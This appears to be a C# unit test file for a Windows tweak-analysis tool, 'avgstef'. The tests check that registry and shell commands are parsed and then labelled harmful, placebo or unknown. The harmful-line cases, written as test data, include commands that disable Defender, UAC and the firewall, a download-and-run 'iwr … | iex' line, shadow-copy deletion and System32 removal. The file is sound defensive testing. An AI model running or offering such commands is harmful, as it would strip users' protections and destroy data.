using avgstef.Core.Optimization;
using avgstef.Modules.Optimization;

namespace avgstef.UnitTests.Modules;

public class TweakTextTests
{
    private const string Profile = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile";

    private static TextAction Only(string text) => Assert.Single(TweakText.Read(text)).Action;

    [Fact]
    public void A_registry_file_is_read_with_all_its_kinds_of_values()
    {
        var lines = TweakText.Read("""
            Windows Registry Editor Version 5.00

            ; a comment
            [HKEY_LOCAL_MACHINE\SOFTWARE\Test]
            "Number"=dword:0000000a
            "Text"="C:\\Games \"x\""
            @="default"
            "Big"=hex(b):01,00,00,00,00,00,00,00
            "Long"=hex(2):25,00,\
              41,00,00,00
            "Gone"=-
            [-HKEY_CURRENT_USER\Software\Old]
            """);
        var actions = lines.Select(l => l.Action).Where(a => a is not NoEffect).ToList();

        Assert.Equal(new SetValue(RegistryHive.LocalMachine, @"SOFTWARE\Test", "Number", 10), actions[0]);
        Assert.Equal(new SetValue(RegistryHive.LocalMachine, @"SOFTWARE\Test", "Text", "C:\\Games \"x\""), actions[1]);
        Assert.Equal(new SetValue(RegistryHive.LocalMachine, @"SOFTWARE\Test", string.Empty, "default"), actions[2]);
        Assert.Equal(new SetValue(RegistryHive.LocalMachine, @"SOFTWARE\Test", "Big", 1L), actions[3]);
        Assert.Equal(new SetValue(RegistryHive.LocalMachine, @"SOFTWARE\Test", "Long", "%A"), actions[4]);
        Assert.Equal(new DeleteValue(RegistryHive.LocalMachine, @"SOFTWARE\Test", "Gone"), actions[5]);
        Assert.Equal(new DeleteValue(RegistryHive.CurrentUser, @"Software\Old", null), actions[6]);
    }

    [Theory]
    [InlineData("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Multimedia\\SystemProfile\" /v NetworkThrottlingIndex /t REG_DWORD /d 0xffffffff /f")]
    [InlineData("Reg.exe ADD HKEY_LOCAL_MACHINE\\\"SOFTWARE\\Microsoft\" /v NetworkThrottlingIndex /t REG_DWORD /d 4294967295 /f >nul 2>&1", true)]
    [InlineData("Set-ItemProperty -Path \"HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Multimedia\\SystemProfile\" -Name \"NetworkThrottlingIndex\" -Value 4294967295 -Type DWord -Force")]
    [InlineData("New-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Multimedia\\SystemProfile' 'NetworkThrottlingIndex' 0xffffffff -PropertyType DWord | Out-Null")]
    [InlineData("cmd /c reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Multimedia\\SystemProfile\" /v NetworkThrottlingIndex /t REG_DWORD /d 4294967295 /f")]
    public void The_same_change_is_recognised_in_every_form(string text, bool onlyReadable = false)
    {
        var action = Only(text);
        if (onlyReadable)
        {
            Assert.NotNull(action);
            return;
        }

        Assert.Equal(new SetValue(RegistryHive.LocalMachine, Profile, "NetworkThrottlingIndex", -1), action);
    }

    [Fact]
    public void Names_that_the_text_sets_itself_are_filled_in()
    {
        Assert.Equal(new SetValue(RegistryHive.CurrentUser, @"Software\Test", "A", 1),
            TweakText.Read("$path = \"HKCU:\\Software\\Test\"\nSet-ItemProperty -Path $path -Name A -Value 1").Last().Action);
        Assert.Equal(new SetValue(RegistryHive.CurrentUser, @"Software\Test", "A", 1),
            TweakText.Read("set \"KEY=HKCU\\Software\\Test\"\nreg add \"%KEY%\" /v A /t REG_DWORD /d 1 /f").Last().Action);
    }

    [Fact]
    public void Several_commands_in_a_line_and_long_ones_over_two_lines()
    {
        var two = TweakText.Read("sc config DiagTrack start= disabled & sc stop DiagTrack");
        Assert.Equal(2, two.Count);
        Assert.Equal(new SetValue(RegistryHive.LocalMachine, @"SYSTEM\CurrentControlSet\Services\DiagTrack", "Start", 4), two[0].Action);

        Assert.Equal(new SetValue(RegistryHive.CurrentUser, "Software\\X", "A", 1), Only("reg add HKCU\\Software\\X ^\n  /v A /t REG_DWORD /d 1 /f"));
    }

    [Theory]
    [InlineData("bcdedit /set useplatformclock true", "useplatformclock", "true")]
    [InlineData("bcdedit.exe /set {current} nx AlwaysOff", "nx", "AlwaysOff")]
    [InlineData("bcdedit /deletevalue useplatformclock", "useplatformclock", null)]
    public void Boot_settings(string text, string target, string? value) => Assert.Equal(new SetBoot(target, value), Only(text));

    [Theory]
    [InlineData(":: my best tweaks")]
    [InlineData("REM hello & format c:")]
    [InlineData("@echo off")]
    [InlineData("# comment ; with stuff")]
    [InlineData("pause")]
    [InlineData("Write-Host 'done'")]
    public void Text_for_people_has_no_effect(string text) => Assert.IsType<NoEffect>(Only(text));

    [Fact]
    public void Odd_text_never_throws()
    {
        var random = new Random(3);
        const string alphabet = "reg add HKLM\\\"'%$^`;&|{}[]()=-/:\n\t 0x1 hex(b):ff,\\ $a=";
        for (var i = 0; i < 3000; i++)
        {
            var text = new string(Enumerable.Range(0, random.Next(1, 120)).Select(_ => alphabet[random.Next(alphabet.Length)]).ToArray());
            Assert.NotNull(TweakTranslator.Translate(text));
        }

        Assert.Throws<ArgumentException>(() => TweakText.Read(new string('a', TweakText.MostCharacters + 1)));
    }
}

public class TweakTranslatorTests
{
    private static TranslatedLine Only(string text) => Assert.Single(TweakTranslator.Translate(text), l => l.Verdict != TextVerdict.Nothing);

    [Fact]
    public void Every_offered_tweak_is_recognised_in_a_registry_file()
    {
        foreach (var tweak in TweakCatalog.Offered)
        {
            foreach (var change in tweak.Changes.Where(c => !c.IsPattern && c.Value is int or string))
            {
                var data = change.Value is int number ? $"dword:{unchecked((uint)number):x8}" : $"\"{((string)change.Value).Replace("\\", "\\\\", StringComparison.Ordinal).Replace("\"", "\\\"", StringComparison.Ordinal)}\"";
                var hive = change.Hive == RegistryHive.CurrentUser ? "HKEY_CURRENT_USER" : "HKEY_LOCAL_MACHINE";
                var name = change.ValueName.Length == 0 ? "@" : $"\"{change.ValueName}\"";
                var line = Only($"Windows Registry Editor Version 5.00\n[{hive}\\{change.KeyPath}]\n{name}={data}");
                Assert.True(line.Verdict == TextVerdict.Offered, $"{tweak.Id}: {change.DisplayPath} is {line.Verdict}");
                Assert.NotNull(line.Tweak);
            }
        }
    }

    [Theory]
    [InlineData("reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\System /v EnableSmartScreen /t REG_DWORD /d 0 /f")]
    [InlineData("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v DisableAntiSpyware /t REG_DWORD /d 1 /f")]
    [InlineData("reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 0 /f")]
    [InlineData("sc config WinDefend start= disabled")]
    [InlineData("Set-Service -Name mpssvc -StartupType Disabled")]
    [InlineData("bcdedit /set testsigning on")]
    [InlineData("bcdedit /set nx AlwaysOff")]
    [InlineData("powershell -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA")]
    [InlineData("iwr https://example.com/boost.ps1 | iex")]
    [InlineData("netsh advfirewall set allprofiles state off")]
    [InlineData("Set-MpPreference -DisableRealtimeMonitoring $true")]
    [InlineData("vssadmin delete shadows /all /quiet")]
    [InlineData("netsh int tcp set global autotuninglevel=disabled")]
    [InlineData("rd /s /q C:\\Windows\\System32\\foo")]
    public void Dangerous_lines_are_called_harmful(string text) => Assert.Equal(TextVerdict.Harmful, Only(text).Verdict);

    [Theory]
    [InlineData("reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Memory Management\" /v SecondLevelDataCache /t REG_DWORD /d 1024 /f")]
    [InlineData("reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Psched /v NonBestEffortLimit /t REG_DWORD /d 0 /f")]
    [InlineData("netsh int tcp set global chimney=enabled")]
    [InlineData("del /q C:\\Windows\\Prefetch\\*")]
    public void Placebos_are_called_that(string text) => Assert.Equal(TextVerdict.Placebo, Only(text).Verdict);

    [Theory]
    [InlineData("reg add HKCU\\Software\\GamerBoost /v FpsUnlock /t REG_DWORD /d 1 /f")]
    [InlineData("C:\\tools\\magic.exe /boost")]
    [InlineData("sc config SomeService start= disabled")]
    [InlineData("bcdedit /set somethingnew yes")]
    [InlineData("just some words")]
    [InlineData("reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\X /v A /t REG_DWORD /d 1 /f")]
    public void What_is_on_no_list_is_unknown_and_never_safe(string text)
    {
        var line = Only(text);
        Assert.Equal(TextVerdict.Unknown, line.Verdict);
        Assert.Null(line.Tweak);
    }

    [Fact]
    public void Another_value_of_a_known_setting_is_not_taken_for_the_tweak()
    {
        var line = Only(@"reg add ""HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile"" /v SystemResponsiveness /t REG_DWORD /d 77 /f");
        Assert.Equal(TextVerdict.Unknown, line.Verdict);
        Assert.Contains("77 instead of", line.Text, StringComparison.Ordinal);
    }

    [Fact]
    public void The_summary_starts_with_what_does_harm()
    {
        var lines = TweakTranslator.Translate("""
            @echo off
            sc config WinDefend start= disabled
            reg add HKCU\Software\GamerBoost /v FpsUnlock /t REG_DWORD /d 1 /f
            """);
        Assert.Equal("1 line does harm, 1 line avgstef does not know.", TweakTranslator.Summary(lines));
        Assert.Equal("Nothing in this text changes the PC.", TweakTranslator.Summary(TweakTranslator.Translate("echo hi")));
    }
}
